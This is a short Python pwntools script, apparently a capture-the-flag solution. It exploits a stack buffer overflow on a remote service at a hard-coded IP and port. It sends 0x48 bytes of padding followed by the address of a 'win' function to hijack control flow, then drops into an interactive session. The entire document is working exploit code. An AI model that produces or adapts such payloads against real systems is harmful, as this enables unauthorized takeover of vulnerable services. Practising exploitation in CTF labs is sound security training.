from pwn import *

context(arch = 'amd64', os = 'linux', log_level = 'debug')

p = remote('43.108.37.178', 32855)
# win	.text	00000000004011E2	00000067	00000018		.	.	.	.	.	.	B	.	.	.
payload = flat(b'a' * (0x40 + 0x8), p64(0x4011E2))

p.recvline(b'Input access token:\n')
p.sendline(payload)

p.interactive()
